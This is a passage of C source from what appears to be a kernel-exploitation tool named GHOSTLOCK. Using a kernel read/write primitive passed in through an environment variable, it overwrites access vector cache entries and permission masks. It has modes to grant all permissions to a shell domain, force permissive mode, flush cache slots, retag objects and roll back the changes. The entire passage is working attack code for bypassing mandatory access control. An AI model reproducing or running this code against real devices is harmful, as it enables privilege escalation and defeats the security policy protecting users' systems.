        if (write_cmp(cookie, slot, &head, &zero, 8)) { ++failed; continue; }
        uint64_t back = 0;
        if (read_mem(cookie, slot, &back, 8) || back) { ++failed; continue; }
        ++zeroed;
    }
    uint32_t active = 0, cur_active = 0;
    if (read_mem(cookie, avc + PERM_AVC_ACTIVE_OFF, &cur_active, 4) == 0 && cur_active) {
        if (write_cmp(cookie, avc + PERM_AVC_ACTIVE_OFF, &cur_active, &active, 4))
            printf("FLUSH active_write_failed\n");
    }
    printf("FLUSH slots_zeroed=%u failed=%u threshold=0x%08x\n", zeroed, failed, big);
    return failed ? 5 : 0;
}
/* Reverse-order rollback of the shell-domain AVC hold driven by the receipt
 * file written by --grantall: each line carries node and the original mask. */
static int rollbackavc_mode(uint64_t avc, const char *receipt) {
    (void)avc;
    uint64_t cookie[2];
    if (parse_cookie(getenv("GHOSTLOCK_KRW_COOKIE"), cookie)) return 8;
    uint64_t seed = 0;
    if (getrandom(&seed, sizeof(seed), 0) != (ssize_t)sizeof(seed) || !seed) return 8;
    g_sequence = seed;
    FILE *f = fopen(receipt, "r");
    if (!f) { printf("ROLLBACK no_receipt %s\n", receipt); return 8; }
    char line[512];
    unsigned restored = 0, skipped = 0, failed = 0;
    while (fgets(line, sizeof(line), f)) {
        char *np = strstr(line, "node=0x");
        char *bp = strstr(line, "before=0x");
        if (!np || !bp) continue;
        uint64_t node = strtoull(np + 7, NULL, 16);
        uint32_t before = (uint32_t)strtoul(bp + 9, NULL, 16);
        uint32_t cur = 0, verify = 0;
        if (read_mem(cookie, node + 0x2c, &cur, 4)) { ++failed; continue; }
        if (cur == before) { ++skipped; continue; }
        if (write_cmp(cookie, node + 0x2c, &cur, &before, 4) ||
            read_mem(cookie, node + 0x2c, &verify, 4) || verify != before) {
            ++failed;
            continue;
        }
        ++restored;
    }
    fclose(f);
    printf("ROLLBACK restored=%u already=%u failed=%u\n", restored, skipped, failed);
    return failed ? 5 : 0;
}
int main(int argc, char **argv) {
    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc >= 2 && strcmp(argv[1], "--try") == 0 && argc == 5) {
        uint64_t start = strtoull(argv[2], NULL, 0);
        unsigned sid = (unsigned)strtoul(argv[3], NULL, 10);
        return try_mode(start, sid, argv[4]);
    }
    if (argc >= 2 && strcmp(argv[1], "--rollbackavc") == 0 && argc == 4) {
        return rollbackavc_mode(strtoull(argv[2], NULL, 0), argv[3]);
    }
    if (argc >= 2 && strcmp(argv[1], "--avcflush") == 0 && argc == 3) {
        return avcflush_mode(strtoull(argv[2], NULL, 0));
    }
    if (argc >= 2 && strcmp(argv[1], "--permissive") == 0 && argc == 4) {
        return permissive_mode(strtoull(argv[2], NULL, 0), strtoull(argv[3], NULL, 0));
    }
    if (argc >= 2 && strcmp(argv[1], "--retag") == 0 && argc == 7) {
        return retag_mode(strtoull(argv[2], NULL, 0), (unsigned)strtoul(argv[3], NULL, 0),
                          (unsigned)strtoul(argv[4], NULL, 0),
                          (unsigned)strtoul(argv[5], NULL, 0),
                          (uint32_t)strtoul(argv[6], NULL, 16));
    }
    if (argc >= 2 && strcmp(argv[1], "--grantall") == 0 && argc == 6) {
        return grantall_mode(strtoull(argv[2], NULL, 0), (unsigned)strtoul(argv[3], NULL, 0),
                             (unsigned)strtoul(argv[4], NULL, 0),
                             (uint32_t)strtoul(argv[5], NULL, 16));
    }
    if (argc >= 2 && strcmp(argv[1], "--grant") == 0 && argc == 7) {
        return grant_mode(strtoull(argv[2], NULL, 0), (unsigned)strtoul(argv[3], NULL, 0),
                          (unsigned)strtoul(argv[4], NULL, 0),
                          (unsigned)strtoul(argv[5], NULL, 0),
                          (uint32_t)strtoul(argv[6], NULL, 16));
    }
    if (argc >= 2 && strcmp(argv[1], "--scanavc") == 0 && argc >= 3) {
        unsigned filt = argc > 3 ? (unsigned)strtoul(argv[3], NULL, 0) : 0U;
        int verbose = argc > 4 ? (int)strtol(argv[4], NULL, 0) : 0;
        return scanavc_mode(strtoull(argv[2], NULL, 0), filt, verbose);
    }
    if (argc >= 2 && strcmp(argv[1], "--avc") == 0 && argc >= 3) {
        unsigned win = argc > 3 ? (unsigned)strtoul(argv[3], NULL, 0) : 0x100U;
        return avc_mode(strtoull(argv[2], NULL, 0), win);
    }
    if (argc >= 2 && strcmp(argv[1], "--range") == 0 && argc == 6) {
        uint64_t start = strtoull(argv[2], NULL, 0);
        return range_mode(start, (unsigned)strtoul(argv[3], NULL, 10),
                          (unsigned)strtoul(argv[4], NULL, 10), argv[5]);
    }
    if (argc >= 2 && strcmp(argv[1], "--sweep") == 0 && argc == 4) {
        uint64_t start = strtoull(argv[2], NULL, 0);
        char self[256];
        ssize_t got = readlink("/proc/self/exe", self, sizeof(self) - 1U);
        if (got <= 0) return 8;
        self[got] = 0;
        return sweep_mode(start, argv[3], self);
    }
    fprintf(stderr, "usage: %s --try <P_hex> <sid> <policy|-> | --sweep <P_hex> <policy>\n",
            argv[0]);
    return 9;
}
